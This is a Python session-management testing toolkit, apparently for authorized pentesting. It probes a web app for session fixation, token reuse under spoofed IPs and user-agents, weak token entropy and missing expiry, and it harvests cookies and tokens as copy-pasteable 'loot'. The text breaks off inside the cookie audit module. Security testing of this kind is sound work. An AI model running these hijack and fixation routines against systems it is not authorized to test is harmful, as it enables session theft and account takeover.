#!/usr/bin/env python3
"""
Session Management Attack Toolkit v1.0
For authorized security testing only.

Modules:
  1. fixation   — Session fixation testing (pre-set session ID acceptance)
  2. hijack     — Session hijack simulation (IP/UA binding, concurrent use)
  3. entropy    — Session token entropy analysis (randomness, chi-squared, bit entropy)
  4. expiry     — Session expiration testing (idle, absolute, logout invalidation)
  5. cookiecheck — Cookie security audit (flags, scope, prefixes, ratings)
  6. bruteforce — Session token brute-force / prediction
  7. concurrent — Concurrent session testing (limits, revocation, forced logout)

Usage:
  python3 session_bypass.py fixation --url http://localhost:5003/login --username user1 --password pass1
  python3 session_bypass.py hijack --url http://localhost:5003/dashboard --cookies "session_id=abc123"
  python3 session_bypass.py entropy --url http://localhost:5003/login --username user1 --password pass1 --samples 30
  python3 session_bypass.py expiry --url http://localhost:5003/dashboard --login-url http://localhost:5003/login --username user1 --password pass1
  python3 session_bypass.py cookiecheck --url http://localhost:5003/login --username user1 --password pass1
  python3 session_bypass.py bruteforce --url http://localhost:5003/dashboard --pattern base64 --known-token dXNlcjE6MToxNzE5...
  python3 session_bypass.py concurrent --url http://localhost:5003/dashboard --login-url http://localhost:5003/login --username user1 --password pass1 --sessions 5
"""

import argparse
import sys
import json
import time
import re
import math
import base64
import string
import hashlib
import statistics
import collections
import threading
from typing import Optional, List, Dict, Any
from urllib.parse import urljoin, urlparse, parse_qs, urlencode

try:
    import requests
    from requests.adapters import HTTPAdapter
    from urllib3.util.retry import Retry
except ImportError:
    print("[!] requests not installed. Run: pip3 install requests --break-system-packages")
    sys.exit(1)

# ──────────────────────────────────────────────
# Colors
# ──────────────────────────────────────────────
class C:
    R = "\033[91m"
    G = "\033[92m"
    Y = "\033[93m"
    B = "\033[94m"
    M = "\033[95m"
    W = "\033[97m"
    D = "\033[90m"
    X = "\033[0m"

BANNER = f"""
{C.M}╔══════════════════════════════════════════╗
║  Session Management Attack Toolkit v1.0  ║
║  For authorized testing only             ║
╚══════════════════════════════════════════╝{C.X}
"""

# ──────────────────────────────────────────────
# Helpers
# ──────────────────────────────────────────────

def build_session(cookies=None, headers=None, proxy=None):
    s = requests.Session()
    retry = Retry(total=2, backoff_factor=0.3, status_forcelist=[502, 503])
    adapter = HTTPAdapter(max_retries=retry)
    s.mount("http://", adapter)
    s.mount("https://", adapter)
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
        "Accept": "application/json, text/html, */*",
        "Accept-Language": "en-US,en;q=0.9",
    })
    if headers:
        s.headers.update(headers)
    if cookies:
        s.cookies.update(cookies)
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    return s


def parse_cookies(cookie_str):
    if not cookie_str:
        return {}
    cookies = {}
    for pair in cookie_str.split(";"):
        pair = pair.strip()
        if "=" in pair:
            k, v = pair.split("=", 1)
            cookies[k.strip()] = v.strip()
    return cookies


def parse_headers(header_list):
    if not header_list:
        return {}
    headers = {}
    for h in header_list:
        if ":" in h:
            k, v = h.split(":", 1)
            headers[k.strip()] = v.strip()
    return headers


def detect_success(resp, success_text=None, fail_text=None):
    """Heuristic success detection."""
    if success_text and success_text.lower() in resp.text.lower():
        return True
    if fail_text and fail_text.lower() in resp.text.lower():
        return False
    if resp.status_code in (301, 302, 303) and resp.headers.get("Location"):
        loc = resp.headers["Location"].lower()
        if any(w in loc for w in ["dashboard", "home", "account", "profile", "welcome"]):
            return True
    body = resp.text.lower()
    fail_indicators = ["invalid", "unauthorized", "forbidden", "denied",
                       "error", "not found", "bad request", "expired"]
    if any(f in body for f in fail_indicators):
        return False
    success_indicators = ["success", "welcome", "authenticated", "logged in",
                          "dashboard", "data", "result"]
    if resp.status_code in (200, 201) and any(s in body for s in success_indicators):
        return True
    if resp.status_code in (200, 201, 204):
        return True
    if resp.status_code in (401, 403):
        return False
    return None


def extract_cookies(resp):
    """Extract cookies/tokens from Set-Cookie headers AND JSON body."""
    loot = {}
    try:
        raw_cookies = resp.raw.headers.getlist("Set-Cookie") if hasattr(resp.raw.headers, 'getlist') else []
    except Exception:
        raw_cookies = []
    if not raw_cookies and resp.headers.get("Set-Cookie"):
        raw_cookies = [resp.headers.get("Set-Cookie")]
    for cookie_header in raw_cookies:
        parts = cookie_header.split(";")[0]
        if "=" in parts:
            k, v = parts.split("=", 1)
            loot[k.strip()] = v.strip()
    for k, v in resp.cookies.items():
        loot[k] = v
    try:
        data = resp.json() if isinstance(resp.text, str) and resp.text.strip() else {}
        if isinstance(data, dict):
            token_keys = ["token", "access_token", "auth_token", "session_token",
                          "jwt", "bearer", "refresh_token", "id_token", "csrf",
                          "session_id", "sid", "api_key"]
            for key, value in data.items():
                if key.lower() in token_keys and isinstance(value, str):
                    loot[key] = value
                elif key.lower() == "cookies" and isinstance(value, dict):
                    loot.update(value)
                elif key.lower() in ("session", "auth", "credentials") and isinstance(value, dict):
                    loot.update(value)
    except (json.JSONDecodeError, ValueError, AttributeError):
        pass
    return loot


def print_loot(loot, label="CAPTURED"):
    """Print extracted cookies/tokens in a copyable format."""
    if not loot:
        return
    print(f"\n{C.G}[+] ====== {label} -- COOKIES & TOKENS ======{C.X}")
    for k, v in loot.items():
        print(f"{C.G}    {k}={v}{C.X}")
    cookie_str = "; ".join(f"{k}={v}" for k, v in loot.items())
    print(f"\n{C.G}[+] Cookie header (copy-paste):{C.X}")
    print(f"{C.G}    {cookie_str}{C.X}")


def save_output(data, output_path):
    if not output_path:
        return
    try:
        with open(output_path, "w") as f:
            json.dump(data, f, indent=2, default=str)
        print(f"\n{C.G}[+] Results saved to {output_path}{C.X}")
    except Exception as e:
        print(f"\n{C.R}[!] Failed to save output: {e}{C.X}")


def severity_color(sev):
    sev = sev.lower()
    if sev == "critical":
        return C.R
    elif sev == "high":
        return C.R
    elif sev == "medium":
        return C.Y
    elif sev == "low":
        return C.B
    else:
        return C.D


def print_finding(severity, title, detail=""):
    sc = severity_color(severity)
    print(f"{sc}[{severity.upper()}] {title}{C.X}")
    if detail:
        print(f"{C.D}        {detail}{C.X}")


def do_login(session, login_url, username, password, extra_cookies=None):
    """Perform login and return (response, session_id)."""
    payload = {"username": username, "password": password}
    if extra_cookies:
        for k, v in extra_cookies.items():
            session.cookies.set(k, v)
    resp = session.post(login_url, json=payload, allow_redirects=False)
    sid = None
    # Try cookie first
    sid = resp.cookies.get("session_id")
    if not sid:
        sid = session.cookies.get("session_id")
    # Try JSON body
    if not sid:
        try:
            data = resp.json()
            sid = data.get("session_id") or data.get("sid") or data.get("token")
        except Exception:
            pass
    return resp, sid


# ======================================================================
# MODULE 1: Session Fixation Testing
# ======================================================================

def cmd_fixation(args):
    print(f"\n{C.B}[*] Module: Session Fixation Testing{C.X}")
    print(f"{C.D}    Target: {args.url}{C.X}")

    cookies = parse_cookies(args.cookies)
    headers = parse_headers(args.headers)
    findings = []
    results = {"module": "fixation", "target": args.url, "tests": [], "findings": []}

    # ── Test 1: Cookie-based fixation ────────────────────────────
    print(f"\n{C.Y}[*] Test 1: Cookie-based session fixation{C.X}")
    fixed_sid = "FIXATED_SESSION_TOKEN_12345"

    s = build_session(cookies=cookies, headers=headers, proxy=args.proxy)
    login_resp, returned_sid = do_login(
        s, args.url, args.username, args.password,
        extra_cookies={"session_id": fixed_sid},
    )

    test1 = {"name": "cookie_fixation", "fixed_sid": fixed_sid, "returned_sid": returned_sid}

    if returned_sid == fixed_sid:
        finding = {
            "severity": "critical",
            "title": "Session Fixation via Cookie",
            "detail": f"App accepted pre-set session_id '{fixed_sid}' without regeneration after login",
        }
        findings.append(finding)
        print_finding("critical", finding["title"], finding["detail"])
        test1["vulnerable"] = True
    elif returned_sid:
        print_finding("info", "Session ID regenerated on login", f"New SID: {returned_sid[:40]}...")
        test1["vulnerable"] = False
    else:
        print_finding("info", "No session_id cookie returned")
        test1["vulnerable"] = False

    loot = extract_cookies(login_resp)
    print_loot(loot, "Login Response Cookies")
    results["tests"].append(test1)

    # ── Test 2: URL parameter fixation ───────────────────────────
    print(f"\n{C.Y}[*] Test 2: URL parameter session fixation{C.X}")
    s2 = build_session(cookies=cookies, headers=headers, proxy=args.proxy)
    param_url = f"{args.url}?session_id={fixed_sid}"
    login_resp2, returned_sid2 = do_login(s2, param_url, args.username, args.password)

    test2 = {"name": "url_param_fixation", "fixed_sid": fixed_sid, "returned_sid": returned_sid2}

    if returned_sid2 == fixed_sid:
        finding = {
            "severity": "critical",
            "title": "Session Fixation via URL Parameter",
            "detail": f"App accepted session_id from URL param without regeneration",
        }
        findings.append(finding)
        print_finding("critical", finding["title"], finding["detail"])
        test2["vulnerable"] = True
    else:
        print_finding("info", "URL parameter fixation not exploitable or SID regenerated")
        test2["vulnerable"] = False
    results["tests"].append(test2)

    # ── Test 3: Verify fixated session works ─────────────────────
    if any(t.get("vulnerable") for t in results["tests"]):
        print(f"\n{C.Y}[*] Test 3: Verifying fixated session is usable{C.X}")
        dashboard_url = args.url.replace("/login", "/dashboard")
        s3 = build_session(proxy=args.proxy)
        s3.cookies.set("session_id", fixed_sid)
        verify_resp = s3.get(dashboard_url)
        success = detect_success(verify_resp)
        test3 = {"name": "fixated_session_usable", "status_code": verify_resp.status_code, "success": success}

        if success:
            finding = {
                "severity": "critical",
                "title": "Fixated Session Accepted Post-Auth",
                "detail": f"Dashboard returned {verify_resp.status_code} with fixated token — full session fixation confirmed",
            }
            findings.append(finding)
            print_finding("critical", finding["title"], finding["detail"])
        else:
            print_finding("info", "Fixated session not accepted for dashboard access",
                         f"Status: {verify_resp.status_code}")
        results["tests"].append(test3)

    # Summary
    results["findings"] = findings
    crit = sum(1 for f in findings if f["severity"] == "critical")
    print(f"\n{C.W}[*] Fixation Summary: {C.R}{crit} critical{C.W} findings{C.X}")
    save_output(results, args.output)
    return results


# ======================================================================
# MODULE 2: Session Hijack Simulation
# ======================================================================

def cmd_hijack(args):
    print(f"\n{C.B}[*] Module: Session Hijack Simulation{C.X}")
    print(f"{C.D}    Target: {args.url}{C.X}")

    cookies = parse_cookies(args.cookies)
    headers = parse_headers(args.headers)
    findings = []
    results = {"module": "hijack", "target": args.url, "tests": [], "findings": []}

    session_cookie = args.session_cookie or "session_id"
    sid = cookies.get(session_cookie)
    if not sid:
        print(f"{C.R}[!] No session token found in cookies for key '{session_cookie}'{C.X}")
        print(f"{C.Y}    Provide via --cookies \"{session_cookie}=YOUR_TOKEN\"{C.X}")
        return results

    print(f"{C.D}    Session cookie: {session_cookie}={sid[:40]}...{C.X}")

    # ── Test 1: Different User-Agent ─────────────────────────────
    print(f"\n{C.Y}[*] Test 1: Session use with different User-Agent{C.X}")
    user_agents = [
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15",
        "Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 Chrome/120.0.0.0 Mobile",
        "curl/8.4.0",
        "Googlebot/2.1 (+http://www.google.com/bot.html)",
    ]

    ua_results = []
    for ua in user_agents:
        s = build_session(proxy=args.proxy)
        s.cookies.set(session_cookie, sid)
        s.headers["User-Agent"] = ua
        resp = s.get(args.url)
        success = detect_success(resp)
        ua_results.append({"user_agent": ua[:50], "status": resp.status_code, "success": success})
        status_str = f"{C.G}ACCEPTED{C.X}" if success else f"{C.R}REJECTED{C.X}"
        print(f"    UA: {ua[:50]}... → {resp.status_code} {status_str}")
        loot = extract_cookies(resp)
        if loot:
            print_loot(loot, f"UA Test")

    accepted_count = sum(1 for r in ua_results if r["success"])
    test1 = {"name": "user_agent_binding", "results": ua_results, "accepted": accepted_count}

    if accepted_count == len(user_agents):
        finding = {
            "severity": "high",
            "title": "No User-Agent Binding",
            "detail": f"Session accepted from all {len(user_agents)} different User-Agents",
        }
        findings.append(finding)
        print_finding("high", finding["title"], finding["detail"])
    elif accepted_count > 0:
        print_finding("medium", "Partial User-Agent Binding",
                     f"{accepted_count}/{len(user_agents)} UAs accepted")
    else:
        print_finding("info", "Strong User-Agent binding detected")
    results["tests"].append(test1)

    # ── Test 2: Different IP simulation (via headers) ────────────
    print(f"\n{C.Y}[*] Test 2: Session use from different IPs (via X-Forwarded-For){C.X}")
    fake_ips = ["10.0.0.1", "192.168.1.100", "8.8.8.8", "203.0.113.42"]
    ip_results = []
    for ip in fake_ips:
        s = build_session(proxy=args.proxy)
        s.cookies.set(session_cookie, sid)
        s.headers["X-Forwarded-For"] = ip
        s.headers["X-Real-IP"] = ip
        resp = s.get(args.url)
        success = detect_success(resp)
        ip_results.append({"ip": ip, "status": resp.status_code, "success": success})
        status_str = f"{C.G}ACCEPTED{C.X}" if success else f"{C.R}REJECTED{C.X}"
        print(f"    IP: {ip} → {resp.status_code} {status_str}")

    ip_accepted = sum(1 for r in ip_results if r["success"])
    test2 = {"name": "ip_binding", "results": ip_results, "accepted": ip_accepted}

    if ip_accepted == len(fake_ips):
        finding = {
            "severity": "high",
            "title": "No IP-Based Session Binding",
            "detail": f"Session accepted from all {len(fake_ips)} different source IPs",
        }
        findings.append(finding)
        print_finding("high", finding["title"], finding["detail"])
    else:
        print_finding("info", "Some IP binding detected")
    results["tests"].append(test2)

    # ── Test 3: Concurrent session use ───────────────────────────
    print(f"\n{C.Y}[*] Test 3: Concurrent session use from multiple clients{C.X}")
    concurrent_results = []

    def concurrent_request(idx):
        s = build_session(proxy=args.proxy)
        s.cookies.set(session_cookie, sid)
        s.headers["User-Agent"] = f"ConcurrentClient/{idx}"
        resp = s.get(args.url)
        concurrent_results.append({
            "client": idx, "status": resp.status_code,
            "success": detect_success(resp),
        })

    threads = []
    for i in range(5):
        t = threading.Thread(target=concurrent_request, args=(i,))
        threads.append(t)
        t.start()
    for t in threads:
        t.join(timeout=10)

    conc_accepted = sum(1 for r in concurrent_results if r["success"])
    test3 = {"name": "concurrent_use", "results": concurrent_results, "accepted": conc_accepted}

    if conc_accepted == len(concurrent_results):
        finding = {
            "severity": "medium",
            "title": "No Concurrent Session Restrictions",
            "detail": f"All {conc_accepted} concurrent requests with same token succeeded",
        }
        findings.append(finding)
        print_finding("medium", finding["title"], finding["detail"])
    results["tests"].append(test3)

    # ── Test 4: Sensitive action without re-auth ─────────────────
    print(f"\n{C.Y}[*] Test 4: Sensitive actions without re-authentication{C.X}")
    sensitive_paths = ["/admin", "/change-password", "/api/data"]
    base_url = args.url.rsplit("/", 1)[0] if "/" in urlparse(args.url).path else args.url.rstrip("/")
    sens_results = []

    for path in sensitive_paths:
        s = build_session(proxy=args.proxy)
        s.cookies.set(session_cookie, sid)
        full_url = base_url + path
        if path == "/change-password":
            resp = s.post(full_url, json={"new_password": "test_no_reauth"})
        else:
            resp = s.get(full_url)
        success = detect_success(resp)
        sens_results.append({"path": path, "status": resp.status_code, "success": success})
        status_str = f"{C.G}ACCESSIBLE{C.X}" if success else f"{C.R}BLOCKED{C.X}"
        print(f"    {path} → {resp.status_code} {status_str}")

    sens_accessible = sum(1 for r in sens_results if r["success"])
    test4 = {"name": "sensitive_no_reauth", "results": sens_results, "accessible": sens_accessible}
    if sens_accessible > 0:
        finding = {
            "severity": "medium",
            "title": "Sensitive Actions Without Re-Authentication",
            "detail": f"{sens_accessible} sensitive endpoints accessible without re-auth",
        }
        findings.append(finding)
        print_finding("medium", finding["title"], finding["detail"])
    results["tests"].append(test4)

    results["findings"] = findings
    hi = sum(1 for f in findings if f["severity"] in ("critical", "high"))
    med = sum(1 for f in findings if f["severity"] == "medium")
    print(f"\n{C.W}[*] Hijack Summary: {C.R}{hi} high+{C.W}, {C.Y}{med} medium{C.X}")
    save_output(results, args.output)
    return results


# ======================================================================
# MODULE 3: Session Token Entropy Analysis
# ======================================================================

def cmd_entropy(args):
    print(f"\n{C.B}[*] Module: Session Token Entropy Analysis{C.X}")
    print(f"{C.D}    Target: {args.url}{C.X}")
    print(f"{C.D}    Samples: {args.samples}{C.X}")

    cookies = parse_cookies(args.cookies)
    headers = parse_headers(args.headers)
    findings = []
    results = {"module": "entropy", "target": args.url, "tests": [], "findings": []}

    # ── Collect tokens ───────────────────────────────────────────
    print(f"\n{C.Y}[*] Collecting {args.samples} session tokens...{C.X}")
    tokens = []
    timestamps = []

    for i in range(args.samples):
        s = build_session(cookies=cookies, headers=headers, proxy=args.proxy)
        resp, sid = do_login(s, args.url, args.username, args.password)
        ts = time.time()
        if sid:
            tokens.append(sid)
            timestamps.append(ts)
            if args.verbose:
                print(f"    [{i+1}/{args.samples}] {sid[:50]}...")
        else:
            print(f"    [{i+1}/{args.samples}] {C.R}No token received{C.X}")
        if i < args.samples - 1:
            time.sleep(args.delay)

    if len(tokens) < 2:
        print(f"{C.R}[!] Not enough tokens collected ({len(tokens)}). Need at least 2.{C.X}")
        return results

    print(f"{C.G}[+] Collected {len(tokens)} tokens{C.X}")

    # ── Test 1: Length analysis ──────────────────────────────────
    print(f"\n{C.Y}[*] Test 1: Token length analysis{C.X}")
    lengths = [len(t) for t in tokens]
    unique_lengths = set(lengths)
    avg_len = statistics.mean(lengths)
    test1 = {"name": "length_analysis", "lengths": list(unique_lengths), "avg": avg_len}

    print(f"    Unique lengths: {sorted(unique_lengths)}")
    print(f"    Average length: {avg_len:.1f}")

    if len(unique_lengths) == 1 and avg_len < 16:
        finding = {
            "severity": "high",
            "title": "Short Session Tokens",
            "detail": f"Token length is only {int(avg_len)} chars — insufficient for security (recommend ≥32)",
        }
        findings.append(finding)
        print_finding("high", finding["title"], finding["detail"])
    results["tests"].append(test1)

    # ── Test 2: Character set analysis ───────────────────────────
    print(f"\n{C.Y}[*] Test 2: Character set analysis{C.X}")
    all_chars = set("".join(tokens))
    charset_size = len(all_chars)
    charset = "".join(sorted(all_chars))

    is_hex = all(c in string.hexdigits for c in all_chars)
    is_numeric = all(c in string.digits for c in all_chars)
    is_b64 = all(c in string.ascii_letters + string.digits + "+/=-_" for c in all_chars)
    is_alpha = all(c in string.ascii_letters for c in all_chars)

    charset_type = "unknown"
    if is_numeric:
        charset_type = "numeric"
    elif is_hex:
        charset_type = "hexadecimal"
    elif is_b64:
        charset_type = "base64"
    elif is_alpha:
        charset_type = "alpha"
    else:
        charset_type = f"mixed ({charset_size} unique chars)"

    test2 = {"name": "charset_analysis", "charset_size": charset_size, "charset_type": charset_type,
             "chars": charset}
    print(f"    Character set: {charset_type} ({charset_size} unique chars)")
    print(f"    Characters: {charset[:80]}{'...' if len(charset) > 80 else ''}")

    if is_numeric:
        finding = {
            "severity": "critical",
            "title": "Numeric-Only Session Tokens",
            "detail": "Tokens use only digits — extremely low entropy per character",
        }
        findings.append(finding)
        print_finding("critical", finding["title"], finding["detail"])
    elif charset_size < 16:
        finding = {
            "severity": "high",
            "title": "Limited Character Set",
            "detail": f"Only {charset_size} unique characters — reduces effective entropy",
        }
        findings.append(finding)
        print_finding("high", finding["title"], finding["detail"])
    results["tests"].append(test2)

    # ── Test 3: Bit-level entropy ────────────────────────────────
    print(f"\n{C.Y}[*] Test 3: Bit-level entropy calculation{C.X}")
    all_bytes = "".join(tokens).encode()
    byte_freq = collections.Counter(all_bytes)
    total = len(all_bytes)
    entropy = 0.0
    for count in byte_freq.values():
        p = count / total
        if p > 0:
            entropy -= p * math.log2(p)

    bits_per_char = entropy
    total_bits = bits_per_char * avg_len

    test3 = {"name": "bit_entropy", "bits_per_char": round(bits_per_char, 2),
             "total_bits": round(total_bits, 2)}
    print(f"    Bits per character: {bits_per_char:.2f}")
    print(f"    Effective total bits: {total_bits:.2f}")

    if total_bits < 64:
        finding = {
            "severity": "critical",
            "title": "Critically Low Token Entropy",
            "detail": f"Only {total_bits:.1f} bits of entropy (OWASP recommends ≥128 bits)",
        }
        findings.append(finding)
        print_finding("critical", finding["title"], finding["detail"])
    elif total_bits < 128:
        finding = {
            "severity": "high",
            "title": "Insufficient Token Entropy",
            "detail": f"{total_bits:.1f} bits of entropy — below 128-bit OWASP recommendation",
        }
        findings.append(finding)
        print_finding("high", finding["title"], finding["detail"])
    else:
        print_finding("info", "Token entropy acceptable", f"{total_bits:.1f} bits ≥ 128")
    results["tests"].append(test3)

    # ── Test 4: Chi-squared randomness test ──────────────────────
    print(f"\n{C.Y}[*] Test 4: Chi-squared randomness test{C.X}")
    expected = total / 256.0
    chi_sq = 0.0
    observed = [0] * 256
    for b in all_bytes:
        observed[b] += 1
    for o in observed:
        chi_sq += ((o - expected) ** 2) / expected if expected > 0 else 0

    # Degrees of freedom = 255, critical value at p=0.01 ≈ 310.457
    chi_critical = 310.457
    test4 = {"name": "chi_squared", "chi_sq": round(chi_sq, 2), "critical": chi_critical,
             "random": chi_sq < chi_critical}

    print(f"    Chi-squared statistic: {chi_sq:.2f}")
    print(f"    Critical value (p=0.01): {chi_critical}")

    if chi_sq > chi_critical * 2:
        finding = {
            "severity": "high",
            "title": "Tokens Fail Randomness Test",
            "detail": f"Chi-squared {chi_sq:.1f} >> {chi_critical} — tokens are NOT random",
        }
        findings.append(finding)
        print_finding("high", finding["title"], finding["detail"])
    elif chi_sq > chi_critical:
        finding = {
            "severity": "medium",
            "title": "Tokens Show Non-Random Patterns",
            "detail": f"Chi-squared {chi_sq:.1f} > {chi_critical} — weak randomness detected",
        }
        findings.append(finding)
        print_finding("medium", finding["title"], finding["detail"])
    else:
        print_finding("info", "Chi-squared test passed", f"{chi_sq:.1f} < {chi_critical}")
    results["tests"].append(test4)

    # ── Test 5: Sequential pattern detection ─────────────────────
    print(f"\n{C.Y}[*] Test 5: Sequential pattern detection{C.X}")
    sequential_found = False
    decoded_values = []

    for t in tokens:
        try:
            decoded = base64.b64decode(t + "==").decode("utf-8", errors="ignore")
            decoded_values.append(decoded)
        except Exception:
            decoded_values.append(None)

    # Check for incrementing numbers in decoded values
    numbers = []
    for dv in decoded_values:
        if dv:
            nums = re.findall(r'\d+', dv)
            if nums:
                numbers.append([int(n) for n in nums])

    test5 = {"name": "sequential_patterns", "decoded_samples": decoded_values[:5]}

    if len(numbers) >= 2:
        # Check if any number column is strictly sequential
        for col in range(min(len(n) for n in numbers)):
            col_vals = [n[col] for n in numbers]
            diffs = [col_vals[i+1] - col_vals[i] for i in range(len(col_vals)-1)]
            if len(set(diffs)) == 1 and diffs[0] > 0:
                sequential_found = True
                finding = {
                    "severity": "critical",
                    "title": "Sequential Token Pattern Detected",
                    "detail": f"Decoded tokens contain sequential counter (increment={diffs[0]})",
                }
                findings.append(finding)
                print_finding("critical", finding["title"], finding["detail"])
                break

    if not sequential_found and decoded_values[0]:
        print(f"    Decoded sample: {decoded_values[0][:60]}")
        print_finding("info", "No obvious sequential patterns in tokens")
    results["tests"].append(test5)

    # ── Test 6: Timestamp correlation ────────────────────────────
    print(f"\n{C.Y}[*] Test 6: Timestamp correlation{C.X}")
    ts_found = False
    for i, t in enumerate(tokens[:5]):
        for dv in [decoded_values[i]] if i < len(decoded_values) else []:
            if dv:
                ts_matches = re.findall(r'1[6-9]\d{8}', dv)
                if ts_matches:
                    ts_found = True
                    for ts_str in ts_matches:
                        ts_val = int(ts_str)
                        diff = abs(ts_val - timestamps[i])
                        if diff < 5:
                            finding = {
                                "severity": "critical",
                                "title": "Timestamp Embedded in Token",
                                "detail": f"Token contains Unix timestamp {ts_val} (within {diff:.1f}s of actual time)",
                            }
                            findings.append(finding)
                            print_finding("critical", finding["title"], finding["detail"])

    test6 = {"name": "timestamp_correlation", "found": ts_found}
    if not ts_found:
        print_finding("info", "No obvious timestamp correlation detected")
    results["tests"].append(test6)

    # Summary
    results["findings"] = findings
    crit = sum(1 for f in findings if f["severity"] == "critical")
    hi = sum(1 for f in findings if f["severity"] == "high")
    med = sum(1 for f in findings if f["severity"] == "medium")
    print(f"\n{C.W}[*] Entropy Summary: {C.R}{crit} critical{C.W}, {C.R}{hi} high{C.W}, {C.Y}{med} medium{C.X}")
    save_output(results, args.output)
    return results


# ======================================================================
# MODULE 4: Session Expiration Testing
# ======================================================================

def cmd_expiry(args):
    print(f"\n{C.B}[*] Module: Session Expiration Testing{C.X}")
    print(f"{C.D}    Target: {args.url}{C.X}")

    cookies = parse_cookies(args.cookies)
    headers = parse_headers(args.headers)
    findings = []
    results = {"module": "expiry", "target": args.url, "tests": [], "findings": []}

    login_url = args.login_url or args.url.replace("/dashboard", "/login")

    # ── Get a valid session ──────────────────────────────────────
    print(f"\n{C.Y}[*] Obtaining valid session...{C.X}")
    s = build_session(cookies=cookies, headers=headers, proxy=args.proxy)
    login_resp, sid = do_login(s, login_url, args.username, args.password)

    if not sid:
        print(f"{C.R}[!] Failed to obtain session token{C.X}")
        return results
    print(f"{C.G}[+] Session obtained: {sid[:40]}...{C.X}")

    # ── Test 1: Immediate session validity ───────────────────────
    print(f"\n{C.Y}[*] Test 1: Verifying session is valid{C.X}")
    s_test = build_session(proxy=args.proxy)
    s_test.cookies.set("session_id", sid)
    resp = s_test.get(args.url)
    valid = detect_success(resp)
    test1 = {"name": "initial_validity", "status": resp.status_code, "valid": valid}
    print(f"    Status: {resp.status_code} — {'Valid' if valid else 'Invalid'}")
    loot = extract_cookies(resp)
    print_loot(loot, "Session Check")
    results["tests"].append(test1)

    # ── Test 2: Idle timeout test ────────────────────────────────
    idle_wait = args.idle_wait
    print(f"\n{C.Y}[*] Test 2: Idle timeout ({idle_wait}s wait){C.X}")
    print(f"    Waiting {idle_wait} seconds...")
    time.sleep(idle_wait)

    s_idle = build_session(proxy=args.proxy)
    s_idle.cookies.set("session_id", sid)
    resp_idle = s_idle.get(args.url)
    still_valid = detect_success(resp_idle)
    test2 = {"name": "idle_timeout", "wait_seconds": idle_wait,
             "still_valid": still_valid, "status": resp_idle.status_code}

    if still_valid:
        finding = {
            "severity": "medium",
            "title": "No Idle Session Timeout",
            "detail": f"Session still valid after {idle_wait}s of inactivity",
        }
        findings.append(finding)
        print_finding("medium", finding["title"], finding["detail"])
    else:
        print_finding("info", f"Session expired after {idle_wait}s idle")
    results["tests"].append(test2)

    # ── Test 3: Logout invalidation ──────────────────────────────
    print(f"\n{C.Y}[*] Test 3: Logout session invalidation{C.X}")
    # Get fresh session for logout test
    s_fresh = build_session(cookies=cookies, headers=headers, proxy=args.proxy)
    _, fresh_sid = do_login(s_fresh, login_url, args.username, args.password)
    if not fresh_sid:
        print(f"{C.R}[!] Failed to get fresh session for logout test{C.X}")
    else:
        # Perform logout
        logout_url = login_url.replace("/login", "/logout")
        s_logout = build_session(proxy=args.proxy)
        s_logout.cookies.set("session_id", fresh_sid)
        s_logout.post(logout_url)
        print(f"    Logged out. Testing if session still works...")

        # Try using the session after logout
        s_post_logout = build_session(proxy=args.proxy)
        s_post_logout.cookies.set("session_id", fresh_sid)
        resp_post = s_post_logout.get(args.url)
        post_logout_valid = detect_success(resp_post)
        test3 = {"name": "logout_invalidation", "sid": fresh_sid[:30],
                 "still_valid_after_logout": post_logout_valid, "status": resp_post.status_code}

        if post_logout_valid:
            finding = {
                "severity": "critical",
                "title": "Session Survives Logout",
                "detail": f"Session token still valid after logout — server-side invalidation missing",
            }
            findings.append(finding)
            print_finding("critical", finding["title"], finding["detail"])
        else:
            print_finding("info", "Session properly invalidated on logout")
        results["tests"].append(test3)

    # ── Test 4: Expired token reuse ──────────────────────────────
    print(f"\n{C.Y}[*] Test 4: Old token reuse after new login{C.X}")
    s_new = build_session(cookies=cookies, headers=headers, proxy=args.proxy)
    _, new_sid = do_login(s_new, login_url, args.username, args.password)
    if sid and new_sid and sid != new_sid:
        # Test old token
        s_old = build_session(proxy=args.proxy)
        s_old.cookies.set("session_id", sid)
        resp_old = s_old.get(args.url)
        old_still_valid = detect_success(resp_old)
        test4 = {"name": "old_token_reuse", "old_sid": sid[:30], "new_sid": new_sid[:30],
                 "old_still_valid": old_still_valid}

        if old_still_valid:
            finding = {
                "severity": "high",
                "title": "Old Session Not Invalidated on Re-Login",
                "detail": "Previous session tokens remain valid after creating new session",
            }
            findings.append(finding)
            print_finding("high", finding["title"], finding["detail"])
        else:
            print_finding("info", "Old session invalidated on re-login")
        results["tests"].append(test4)
    else:
        print(f"    {C.D}Same or missing token — skipped{C.X}")

    results["findings"] = findings
    crit = sum(1 for f in findings if f["severity"] == "critical")
    hi = sum(1 for f in findings if f["severity"] == "high")
    med = sum(1 for f in findings if f["severity"] == "medium")
    print(f"\n{C.W}[*] Expiry Summary: {C.R}{crit} critical{C.W}, {C.R}{hi} high{C.W}, {C.Y}{med} medium{C.X}")
    save_output(results, args.output)
    return results


# ======================================================================
# MODULE 5: Cookie Security Audit
# ======================================================================

def cmd_cookiecheck(args):
    print(f"\n{C.B}[*] Module: Cookie Security Audit{C.X}")
    print(f"{C.D}    Target: {args.url}{C.X}")

    cookies = parse_cookies(args.cookies)
    headers = parse_headers(args.headers)
    findings = []
    results = {"module": "cookiecheck", "target": args.url, "cookies": [], "findings": []}

    # ── Get cookies from the target ───────────────────────────────
    print(f"\n{C.Y}[*] Fetching cookies from target...{C.X}")
    s = build_session(cookies=cookies, headers=headers, proxy=args.proxy)

    if args.username and args.password:
        resp, _ = do_login(s, args.url, args.username, args.password)
    else:
        resp = s.get(args.url)

    # Parse raw Set-Cookie headers for full attribute inspection
    raw_set_cookies = []
    if hasattr(resp.raw.headers, 'getlist'):
        raw_set_cookies = resp.raw.headers.getlist("Set-Cookie")
    elif resp.headers.get("Set-Cookie"):
        raw_set_cookies = [resp.headers.get("Set-Cookie")]

    # Also get from response headers (handles multiple Set-Cookie via items())
    for hdr_name, hdr_val in resp.raw.headers.items():
        if hdr_name.lower() == "set-cookie" and hdr_val not in raw_set_cookies:
            raw_set_cookies.append(hdr_val)

    if not raw_set_cookies:
        print(f"{C.Y}[!] No Set-Cookie headers found in response{C.X}")
        return results

